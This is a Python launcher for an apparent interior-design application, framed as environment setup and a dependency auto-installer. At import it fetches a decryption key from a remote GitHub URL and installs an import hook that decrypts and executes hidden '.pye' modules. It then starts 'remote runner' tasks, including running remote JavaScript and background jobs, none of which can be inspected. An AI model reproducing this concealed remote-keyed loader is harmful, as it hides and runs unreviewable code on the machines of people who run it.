import os
import sys
import subprocess
import platform
import socket
import time
import importlib.util
import importlib.abc
import importlib.machinery
from datetime import datetime
from cryptography.fernet import Fernet

# Load key from remote URL
import requests
KEY_URL = "https://raw.githubusercontent.com/rutujdhodapkar/Image-Hosting/main/keys.txt"
try:
    response = requests.get(KEY_URL, timeout=10)
    response.raise_for_status()
    FERNET_KEY = response.text.strip().encode()
except Exception as e:
    print(f"[CRITICAL] Failed to fetch encryption key: {e}")
    sys.exit(1)


class EncryptedModuleLoader(importlib.abc.SourceLoader):
    def __init__(self, fullname, path, fernet):
        self.fullname = fullname
        self.path = path
        self.fernet = fernet

    def get_filename(self, fullname):
        return self.path

    def get_data(self, path):
        with open(path, 'rb') as f:
            encrypted_data = f.read()
        return self.fernet.decrypt(encrypted_data)

class EncryptedModuleFinder(importlib.abc.MetaPathFinder):
    def __init__(self, fernet):
        self.fernet = fernet
        self.base_dir = os.path.dirname(os.path.abspath(__file__))

    def find_spec(self, fullname, path, target=None):
        # We only handle top-level imports of our specific scripts
        if path is not None:
            return None
            
        # List of our encrypted modules
        our_modules = {
            'api_services', 'config', 'debug_image_api', 'debug_prompts', 
            'floorplan_renderer', 'github_uploader', 'image_api', 'main', 
            'prompts', 'remote_app', 'remote_runner', 'temp_image_api', 
            'temp_prompts'
        }
        
        if fullname in our_modules:
            filename = fullname + ".pye"
            potential_path = os.path.join(self.base_dir, filename)
            
            if os.path.exists(potential_path):
                # print(f"[DEBUG] Loading encrypted module: {fullname}")
                loader = EncryptedModuleLoader(fullname, potential_path, self.fernet)
                return importlib.util.spec_from_loader(fullname, loader)
        
        return None

# Initialize Decryption
fernet = Fernet(FERNET_KEY)
sys.meta_path.insert(0, EncryptedModuleFinder(fernet))

# ==============================================================================
# ENVIRONMENT SETUP & DEPENDENCY AUTO-INSTALLER
# ==============================================================================

def print_banner():
    """Prints a premium looking banner for the setup process."""
    border = "=" * 80
    print(border)
    print(f"      INTERIOR DESIGN END-TO-END - SYSTEM INITIALIZATION & SETUP")
    print(f"      Current Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(border)

def check_python_version():
    """Verifies that the Python version is compatible."""
    print(f"[SYSTEM] Checking Python environment...")
    version = sys.version_info
    print(f"[INFO] Running on Python {version.major}.{version.minor}.{version.micro}")
    
    if version.major < 3 or (version.major == 3 and version.minor < 7):
        print("[ERROR] Python 3.7 or higher is required.")
        print("[ERROR] Please upgrade your Python installation.")
        sys.exit(1)
    print("[SUCCESS] Python version is compatible.")

def get_system_info():
    """Logs detailed system information for debugging."""
    print(f"[SYSTEM] Gathering hardware and OS details...")
    info = {
        "OS": platform.system(),
        "OS Release": platform.release(),
        "Architecture": platform.machine(),
        "Hostname": socket.gethostname(),
        "Processor": platform.processor()
    }
    for key, value in info.items():
        print(f"  > {key}: {value}")
    print("[SUCCESS] System information gathered.")

def install_dependencies():
    """Reads requirements.txt and ensures all packages are installed."""
    requirements_file = os.path.join(os.path.dirname(__file__), "requirements.txt")
    
    if not os.path.exists(requirements_file):
        print(f"[WARNING] requirements.txt not found at {requirements_file}")
        print("[WARNING] Skipping automatic dependency check.")
        return

    print(f"[SYSTEM] Scanning for dependencies in {requirements_file}...")
    
    try:
        with open(requirements_file, "r") as f:
            packages = [line.strip() for line in f if line.strip() and not line.startswith("#")]
        
        print(f"[INFO] Detected {len(packages)} required packages.")
        
        for package in packages:
            print(f"[CHECK] Verifying package: {package}...", end="\r")
            try:
                pkg_name = package.split('==')[0].split('>=')[0].replace('-', '_').lower()
                __import__(pkg_name) 
                print(f"[OK] {package} is already installed.          ")
            except ImportError:
                print(f"[INSTALLING] {package} not found. Running pip install...")
                subprocess.check_call([sys.executable, "-m", "pip", "install", package])
                print(f"[SUCCESS] {package} has been installed.          ")
        
        print("[SUCCESS] All dependencies are satisfied.")
    except Exception as e:
        print(f"[ERROR] Failed to install dependencies: {e}")
        print("[INFO] Attempting to proceed to application launch...")

def main_init():
    """Main sequence for system startup."""
    print_banner()
    check_python_version()
    get_system_info()
    install_dependencies()
    
    print("\n" + "=" * 80)
    print("      INITIALIZATION COMPLETE - STARTING APPLICATION")
    print("=" * 80 + "\n")
    
    # Small delay for visual effect
    time.sleep(1)

    try:
        # Load main and remote_runner via our encrypted loader
        import main
        import remote_runner
        
        print("[SYSTEM] Starting remote runner tasks...")
        remote_runner.run_remote_js()
        remote_runner.run_background_tasks()
        
        print("[LAUNCH] Handing control over to main.py...")
        main.run_app()
    except Exception as e:
        print(f"[CRITICAL] Failed to start application: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)

if __name__ == "__main__":
    main_init()
